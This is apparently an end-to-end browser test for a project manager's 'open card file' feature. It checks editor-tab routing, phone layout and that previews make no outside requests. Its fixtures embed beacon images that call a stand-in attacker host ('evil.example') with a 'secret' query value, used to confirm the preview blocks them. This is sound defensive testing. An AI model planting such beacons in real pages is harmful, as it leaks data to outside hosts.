// Scratch-server E2E for Open on a report card's file (ppm/367): it opens PPM's ordinary editor tab,
// never a tab type of its own. A real server, a real browser, a scratch PPM_RS_HOME and a copy of the
// server binary: nothing of the live instance is read or written.
//
// Card files are seeded straight into the scratch data folder (`card-files/<id>.json` + `.bin`), and
// each is opened through its `/card-file/<id>` address, which runs the same `openCardFile` the card's
// Open button runs (the button itself is covered by tests/web/card-file-open.test.tsx).
//   1. an HTML file whose source is gone -> PPM's copy, an editor tab with the HTML Preview iframe;
//      an <img> to another host inside it makes no request (the preview CSP);
//   2. a Markdown file naming an external picture -> the tab is held: a link, no request;
//   3. a file still in a registered project -> that project's own file, not held;
//   4. a 390 px phone: the preview fits, no sideways scroll; a reload brings no card-file tab back.
//
//   PORT=<odd port> PLAYWRIGHT_MODULE=<playwright-core>/index.mjs CHROME=<chrome.exe> \
//   PPM_RS_BINARY=<ppm.exe|ppm-server> PPM_RS_WEB=<dist/web> node tests/e2e/card-file-open-e2e.mjs <out dir>
//
// Needs Node 22.5+ (`node:sqlite`). Screenshots go to <out dir>.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { createHash } from "node:crypto";
import { chmodSync, copyFileSync, mkdirSync, symlinkSync, writeFileSync } from "node:fs";
import { join, resolve } from "node:path";
import { DatabaseSync } from "node:sqlite";

const out = resolve(process.argv[2] ?? assert.fail("out dir"));
const need = (k) => process.env[k] || assert.fail(k + " is not set");
const port = Number(need("PORT"));
assert.ok(port % 2 === 1 && ![3210, 8080, 8081, 8291, 3291, 8451].includes(port), "an odd scratch port");
const { chromium } = await import(need("PLAYWRIGHT_MODULE"));

const home = join(out, "home"), rsHome = join(out, "rust"), bin = join(out, "bin"), project = join(out, "alpha");
for (const d of [home, rsHome, bin, join(project, "plans"), join(rsHome, "card-files")]) mkdirSync(d, { recursive: true });
const executable = join(bin, process.platform === "win32" ? "ppm-server.exe" : "ppm-server");
copyFileSync(need("PPM_RS_BINARY"), executable);
chmodSync(executable, 0o755);
symlinkSync(need("PPM_RS_WEB"), join(bin, "web"), process.platform === "win32" ? "junction" : "dir");

const EVIL = "https://evil.example";
const files = {
  html: { id: "a1".repeat(16), name: "report.html", text: `<!doctype html><html><body><h1>Gap audit</h1><img alt="beacon" src="${EVIL}/html.png?k=secret"></body></html>` },
  md: { id: "b2".repeat(16), name: "notes.md", text: `# Notes\n\n![beacon](${EVIL}/md.png?k=secret)\n` },
  plan: { id: "c3".repeat(16), name: "plan.md", text: "# The plan\n", source: join(project, "plans", "plan.md") },
};
for (const f of Object.values(files)) {
  const bytes = Buffer.from(f.text);
  writeFileSync(join(rsHome, "card-files", f.id + ".bin"), bytes);
  writeFileSync(join(rsHome, "card-files", f.id + ".json"), JSON.stringify({
    id: f.id, name: f.name, size: bytes.length, kind: "other", mime: "application/octet-stream",
    sha256: createHash("sha256").update(bytes).digest("hex"), projectPath: project, createdAt: new Date().toISOString(),
    ...(f.source ? { sourcePath: f.source } : {}),
  }));
}
writeFileSync(files.plan.source, files.plan.text);

const env = { HOME: home, PPM_HOME: rsHome, PPM_RS_HOME: rsHome, PPM_RS_PORT: String(port), SHELL: "/bin/bash", LANG: "C.UTF-8", PATH: "/usr/bin:/bin" };
if (process.platform === "win32") Object.assign(env, { SystemRoot: process.env.SystemRoot, WINDIR: process.env.WINDIR, PATH: process.env.PATH, TEMP: home, TMP: home, USERPROFILE: home });
const server = spawn(executable, process.platform === "win32" ? ["__serve__", String(port), "127.0.0.1"] : [], { cwd: out, env, windowsHide: true, stdio: ["ignore", "ignore", "ignore"] });
console.log(`Scratch server PID: ${server.pid}`);
process.on("exit", () => { try { process.kill(server.pid, "SIGTERM"); } catch { /* gone */ } });
const base = "http://127.0.0.1:" + port;
let browser;
try {
  for (let i = 0; ; i++) {
    if (await fetch(base + "/api/health").then((r) => r.ok, () => false)) break;
    if (i > 300) assert.fail("server did not start");
    await new Promise((r) => setTimeout(r, 100));
  }
  const db = new DatabaseSync(join(rsHome, "ppm-rs.db"));
  const token = Object.values(db.prepare("SELECT token FROM auth").get())[0];
  db.close();
  const call = async (method, path, body) => {
    const r = await fetch(base + path, { method, headers: { Authorization: "Bearer " + token, "Content-Type": "application/json" }, body: body ? JSON.stringify(body) : undefined });
    return [r.status, await r.json().catch(() => null)];
  };
  assert.equal((await call("POST", "/api/projects", { path: project, name: "alpha" }))[0], 201);
  for (const intro of (await call("GET", "/api/feature-intros"))[1]?.data?.pending ?? []) await call("POST", "/api/feature-intros/" + encodeURIComponent(intro.id) + "/answer", { answer: "off" });
  // The route itself, before any browser: where each file opens.
  const opened = async (f) => (await call("POST", `/api/card-files/${f.id}/open`, {}))[1]?.data;
  assert.equal((await opened(files.plan))?.projectName, "alpha", "a file still in a project opens there");
  assert.match((await opened(files.html))?.filePath ?? "", /card-files[\\/]a1a1.*report\.html$/, "a file with no source opens PPM's copy");

  browser = await chromium.launch({ executablePath: need("CHROME"), headless: true });
  const errors = [];
  const session = async (width, height) => {
    const ctx = await browser.newContext({ viewport: { width, height }, serviceWorkers: "block" });
    await ctx.addInitScript((t) => {
      localStorage.setItem("ppm-auth-token", t);
      localStorage.setItem("ppm-onboarding-v1", JSON.stringify({ version: 1, status: "dismissed", completed: [], skipped: [] }));
    }, token);
    const requests = [];
    ctx.on("request", (r) => requests.push(r.url()));
    const page = await ctx.newPage();
    page.on("pageerror", (e) => errors.push(String(e)));
    return { ctx, page, requests };
  };
  const evil = (requests) => requests.filter((u) => u.startsWith(EVIL));
  const noCardFileTab = (page) => page.locator('[data-tab-id^="card-file"]').count().then((n) => assert.equal(n, 0, "no card-file tab"));
  const shot = (page, name) => page.screenshot({ path: join(out, name + ".png") });

  // ---- desktop 1440x900
  const { ctx, page, requests } = await session(1440, 900);
  await page.goto(`${base}/card-file/${files.html.id}`);
  const frame = page.locator('iframe[title="HTML preview"]');
  await frame.waitFor({ timeout: 60000 });
  await page.locator(`[data-tab-id^="editor"]`).filter({ hasText: "report.html" }).first().waitFor({ timeout: 15000 });
  await noCardFileTab(page);
  await page.frameLocator('iframe[title="HTML preview"]').locator("h1").filter({ hasText: "Gap audit" }).waitFor({ timeout: 30000 });
  await page.waitForTimeout(1500);
  assert.deepEqual(evil(requests), [], "the HTML page's picture on another host is never requested");
  await shot(page, "1-html-preview-desktop");
  console.log("PASS html attachment opens an editor tab with the HTML preview, no card-file tab, no outside request");

  await page.goto(`${base}/card-file/${files.md.id}`);
  await page.locator(`[data-tab-id^="editor"]`).filter({ hasText: "notes.md" }).first().waitFor({ timeout: 30000 });
  await page.locator("h1").filter({ hasText: "Notes" }).first().waitFor({ timeout: 30000 });
  await page.waitForTimeout(1000);
  assert.equal(await page.locator('img[src*="evil.example"]').count(), 0, "no <img> for the external picture");
  assert.ok(await page.locator('a[href*="evil.example/md.png"]').count() >= 1, "the picture is a link");
  assert.deepEqual(evil(requests), [], "the Markdown's external picture is never requested");
  await shot(page, "2-markdown-held-desktop");
  console.log("PASS card-opened markdown is held: a link, no request");

  await page.goto(`${base}/card-file/${files.plan.id}`);
  await page.locator(`[data-tab-id^="editor"]`).filter({ hasText: "plan.md" }).first().waitFor({ timeout: 30000 });
  await page.locator("h1").filter({ hasText: "The plan" }).first().waitFor({ timeout: 30000 });
  await shot(page, "3-project-file-desktop");
  console.log("PASS a file still in its project opens as that project's own file");
  await page.reload();
  await page.waitForTimeout(2500);
  await noCardFileTab(page);
  await ctx.close();

  // ---- phone 390x844
  const phone = await session(390, 844);
  await phone.page.goto(`${base}/card-file/${files.html.id}`);
  await phone.page.locator('iframe[title="HTML preview"]').waitFor({ timeout: 60000 });
  await phone.page.frameLocator('iframe[title="HTML preview"]').locator("h1").filter({ hasText: "Gap audit" }).waitFor({ timeout: 30000 });
  const overflow = await phone.page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
  assert.ok(overflow <= 1, `no sideways scroll on a phone (${overflow}px)`);
  const box = await phone.page.locator('iframe[title="HTML preview"]').boundingBox();
  assert.ok(box && box.x >= -1 && box.x + box.width <= 391 && box.height > 200, "the preview fits the phone");
  assert.deepEqual(evil(phone.requests), []);
  await shot(phone.page, "4-html-preview-phone");
  console.log("PASS phone: the preview fits, no sideways scroll");

  const own = errors.filter((e) => !/localStorage|serviceWorker/.test(e));
  assert.deepEqual(own, [], "no page errors");
  console.log("ALL PASS");
} finally {
  await browser?.close().catch(() => {});
  try { process.kill(server.pid, "SIGTERM"); } catch { /* gone */ }
}
